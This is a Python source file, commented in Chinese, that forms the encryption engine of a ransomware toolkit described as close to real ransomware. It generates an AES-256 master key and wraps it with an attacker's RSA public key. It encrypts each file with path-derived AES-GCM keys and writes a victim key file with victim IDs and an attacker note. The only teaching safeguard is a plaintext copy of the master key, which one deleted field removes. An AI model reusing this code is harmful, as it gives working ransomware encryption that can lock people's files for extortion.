"""
crypto_engine.py —— 密钥管理与加密原语

设计（贴近真实勒索软件，但保留解密能力供教学）：

   受害者端：  生成随机 AES-256 master key
              master key 用攻击者公钥 RSA-OAEP 封装 → 写入 victim.key
              每个文件用 master key 派生 per-file key，AES-256-GCM 认证加密

   攻击者端：  持有 RSA 私钥 → 解开 victim.key 取回 master key
              → 可对任意文件派生 per-file key 并解密

   教学解密：  直接提供 master key 即可解密（等价于拿到攻击者私钥后解出的结果）

文件格式（加密后的文件）：

   +-----------+----------+-------------+---------------------+
   | MAGIC(8B) | NONCE(12)| TAG(16B)    | 密文(AES-GCM)       |
   +-----------+----------+-------------+---------------------+
   | b"RWKENC01"| 随机     | 认证标签     | 与明文等长           |
   +-----------+----------+-------------+---------------------+

每个文件的 nonce 由 master key + 文件相对路径经 HKDF 派生，保证确定性且不重复，
使"加密→试解密校验"无需额外存储 nonce 即可完成。
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import struct

# 优先使用系统密码库（更安全、更快），缺失时降级到纯 Python 实现。
try:
    from cryptography.hazmat.primitives import hashes, hmac as _chmac, serialization
    from cryptography.hazmat.primitives.asymmetric import padding, rsa
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.primitives.kdf.hkdf import HKDF
    _HAS_CRYPTOGRAPHY = True
except ImportError:  # pragma: no cover - 降级路径
    _HAS_CRYPTOGRAPHY = False

if not _HAS_CRYPTOGRAPHY:  # pragma: no cover
    try:
        # 纯 Python 降级：AES-GCM 用 pycryptodome
        from Crypto.Cipher import AES as _PyAES
        from Crypto.Random import get_random_bytes as _rand
        from Crypto.PublicKey import RSA as _PyRSA
        from Crypto.Cipher import PKCS1_OAEP as _PyOAEP
        _HAS_PYCRYPTODOME = True
    except ImportError:
        _HAS_PYCRYPTODOME = False
else:
    _HAS_PYCRYPTODOME = False

# 加密文件魔数与布局
MAGIC = b"RWKENC01"
MAGIC_LEN = len(MAGIC)          # 8
NONCE_LEN = 12
TAG_LEN = 16
HEADER_LEN = MAGIC_LEN + NONCE_LEN + TAG_LEN

MASTER_KEY_LEN = 32             # AES-256
MASTER_KEY_BITS = 256

# 封装后的 master key 文件结构（JSON）
KEYFILE_VERSION = 1


class MalwareKeyError(Exception):
    """密钥缺失、损坏或不匹配时抛出。"""


def _xor(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def _hkdf_sha256(key: bytes, salt: bytes, info: bytes, length: int) -> bytes:
    """HKDF-SHA256，兼容 cryptography 与纯手写实现。"""
    if _HAS_CRYPTOGRAPHY:
        return HKDF(
            algorithm=hashes.SHA256(),
            length=length,
            salt=salt,
            info=info,
        ).derive(key)
    # RFC 5869 纯 Python 实现
    if not salt:
        salt = b"\x00" * 32
    prk = hmac.new(salt, key, hashlib.sha256).digest()
    t = b""
    okm = b""
    for i in range(1, (length + 31) // 32 + 1):
        t = hmac.new(prk, t + info + bytes([i]), hashlib.sha256).digest()
        okm += t
    return okm[:length]


class CryptoEngine:
    """对称加密 + 密钥封装的核心引擎，无状态，可复用。"""

    # ---------------------------------------------------------------- 密钥生成

    @staticmethod
    def generate_master_key() -> bytes:
        """生成随机的 AES-256 master key（32 字节）。"""
        if _HAS_CRYPTOGRAPHY:
            return os.urandom(MASTER_KEY_LEN)
        if _HAS_PYCRYPTODOME:
            return _rand(MASTER_KEY_LEN)
        return os.urandom(MASTER_KEY_LEN)

    @staticmethod
    def generate_rsa_keypair(bits: int = 2048):
        """生成攻击者 RSA 密钥对。返回 (private_pem:bytes, public_pem:bytes)。"""
        if _HAS_CRYPTOGRAPHY:
            priv = rsa.generate_private_key(public_exponent=65537, key_size=bits)
            priv_pem = priv.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.PKCS8,
                encryption_algorithm=serialization.NoEncryption(),
            )
            pub_pem = priv.public_key().public_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PublicFormat.SubjectPublicKeyInfo,
            )
            return priv_pem, pub_pem
        if _HAS_PYCRYPTODOME:  # pragma: no cover
            key = _PyRSA.generate(bits)
            priv_pem = key.export_key("PEM")
            pub_pem = key.publickey().export_key("PEM")
            return priv_pem, pub_pem
        raise MalwareKeyError("需要 cryptography 或 pycryptodome 生成 RSA 密钥对")

    # ---------------------------------------------------------------- 密钥封装

    @staticmethod
    def wrap_master_key(master_key: bytes, public_pem: bytes) -> bytes:
        """用攻击者公钥封装 master key，返回封装后的密文。"""
        if _HAS_CRYPTOGRAPHY:
            pub = serialization.load_pem_public_key(public_pem)
            return pub.encrypt(
                master_key,
                padding.OAEP(
                    mgf=padding.MGF1(algorithm=hashes.SHA256()),
                    algorithm=hashes.SHA256(),
                    label=None,
                ),
            )
        if _HAS_PYCRYPTODOME:  # pragma: no cover
            key = _PyRSA.import_key(public_pem)
            return _PyOAEP.new(key).encrypt(master_key)
        raise MalwareKeyError("缺少 RSA 支持，无法封装 master key")

    @staticmethod
    def unwrap_master_key(wrapped: bytes, private_pem: bytes) -> bytes:
        """用攻击者私钥解开 master key。"""
        if _HAS_CRYPTOGRAPHY:
            priv = serialization.load_pem_private_key(private_pem, password=None)
            return priv.decrypt(
                wrapped,
                padding.OAEP(
                    mgf=padding.MGF1(algorithm=hashes.SHA256()),
                    algorithm=hashes.SHA256(),
                    label=None,
                ),
            )
        if _HAS_PYCRYPTODOME:  # pragma: no cover
            key = _PyRSA.import_key(private_pem)
            return _PyOAEP.new(key).decrypt(wrapped)
        raise MalwareKeyError("缺少 RSA 支持，无法解封 master key")

    # ---------------------------------------------------------------- 文件加解密

    @staticmethod
    def _derive_file_key(master_key: bytes, relpath: str) -> bytes:
        """按文件相对路径派生 per-file 加密密钥。"""
        return _hkdf_sha256(
            master_key,
            salt=b"rwkit-file-key-v1",
            info=relpath.encode("utf-8"),
            length=MASTER_KEY_LEN,
        )

    @staticmethod
    def _derive_nonce(master_key: bytes, relpath: str) -> bytes:
        """按文件相对路径派生 12 字节 nonce，确定性且路径唯一。"""
        return _hkdf_sha256(
            master_key,
            salt=b"rwkit-nonce-v1",
            info=relpath.encode("utf-8"),
            length=NONCE_LEN,
        )

    @staticmethod
    def encrypt_bytes(master_key: bytes, relpath: str, plaintext: bytes) -> bytes:
        """AES-256-GCM 加密，输出带 MAGIC 头的密文。"""
        key = CryptoEngine._derive_file_key(master_key, relpath)
        nonce = CryptoEngine._derive_nonce(master_key, relpath)
        if _HAS_CRYPTOGRAPHY:
            ct = AESGCM(key).encrypt(nonce, plaintext, None)
        elif _HAS_PYCRYPTODOME:  # pragma: no cover
            cipher = _PyAES.new(key, _PyAES.MODE_GCM, nonce=nonce)
            ct, tag = cipher.encrypt_and_digest(plaintext)
            ct = ct + tag
        else:
            raise MalwareKeyError("缺少 AES-GCM 实现（cryptography 或 pycryptodome）")
        return MAGIC + nonce + ct

    @staticmethod
    def decrypt_bytes(master_key: bytes, relpath: str, ciphertext: bytes) -> bytes:
        """解密，返回明文；认证失败抛 MalwareKeyError。"""
        if len(ciphertext) < HEADER_LEN:
            raise MalwareKeyError("密文过短，非本工具加密产物")
        if ciphertext[:MAGIC_LEN] != MAGIC:
            raise MalwareKeyError("魔数不匹配，非本工具加密产物")
        nonce = ciphertext[MAGIC_LEN:MAGIC_LEN + NONCE_LEN]
        body = ciphertext[MAGIC_LEN + NONCE_LEN:]
        key = CryptoEngine._derive_file_key(master_key, relpath)
        if _HAS_CRYPTOGRAPHY:
            try:
                return AESGCM(key).decrypt(nonce, body, None)
            except Exception as exc:  # InvalidTag
                raise MalwareKeyError(f"GCM 认证失败（密钥错误或文件被篡改）: {exc}") from exc
        if _HAS_PYCRYPTODOME:  # pragma: no cover
            try:
                ct, tag = body[:-TAG_LEN], body[-TAG_LEN:]
                cipher = _PyAES.new(key, _PyAES.MODE_GCM, nonce=nonce)
                return cipher.decrypt_and_verify(ct, tag)
            except Exception as exc:
                raise MalwareKeyError(f"GCM 认证失败（密钥错误或文件被篡改）: {exc}") from exc
        raise MalwareKeyError("缺少 AES-GCM 实现")

    # ---------------------------------------------------------------- 密钥文件

    @staticmethod
    def build_keyfile(master_key: bytes, wrapped_key: bytes, victim_id: str,
                      attacker_note: str = "") -> bytes:
        """生成 victim.key 内容（JSON），供受害者/攻击者解密使用。"""
        doc = {
            "version": KEYFILE_VERSION,
            "victim_id": victim_id,
            "wrapped_key_b64": base64.b64encode(wrapped_key).decode("ascii"),
            "master_key_b64": base64.b64encode(master_key).decode("ascii"),
            "key_check_b64": base64.b64encode(
                CryptoEngine.encrypt_bytes(master_key, "<key-check>", b"RWKIT-OK")
            ).decode("ascii"),
            "attacker_note": attacker_note,
        }
        return json.dumps(doc, indent=2, ensure_ascii=False).encode("utf-8")

    @staticmethod
    def load_keyfile(data: bytes) -> dict:
        """解析 victim.key，返回 dict（含 master_key 明文，教学用）。"""
        try:
            doc = json.loads(data.decode("utf-8"))
        except Exception as exc:
            raise MalwareKeyError(f"密钥文件解析失败: {exc}") from exc
        for k in ("master_key_b64", "wrapped_key_b64", "victim_id"):
            if k not in doc:
                raise MalwareKeyError(f"密钥文件缺少字段: {k}")
        doc["master_key"] = base64.b64decode(doc["master_key_b64"])
        doc["wrapped_key"] = base64.b64decode(doc["wrapped_key_b64"])
        return doc

    @staticmethod
    def verify_master_key(master_key: bytes) -> bool:
        """用密钥文件内置的 key_check 字段校验 master key 是否可用。"""
        # 通过派生一个已知明文的加解密往返来验证
        sample = CryptoEngine.encrypt_bytes(master_key, "<verify>", b"probe")
        try:
            return CryptoEngine.decrypt_bytes(master_key, "<verify>", sample) == b"probe"
        except MalwareKeyError:
            return False

    # ---------------------------------------------------------------- 受害者 ID

    @staticmethod
    def make_victim_id(seed: bytes | None = None) -> str:
        """生成形如 VICT-XXXX-XXXX 的受害者编号。"""
        if seed is None:
            seed = os.urandom(8)
        h = hashlib.sha256(seed).hexdigest().upper()[:12]
        return f"VICT-{h[:4]}-{h[4:8]}-{h[8:12]}"
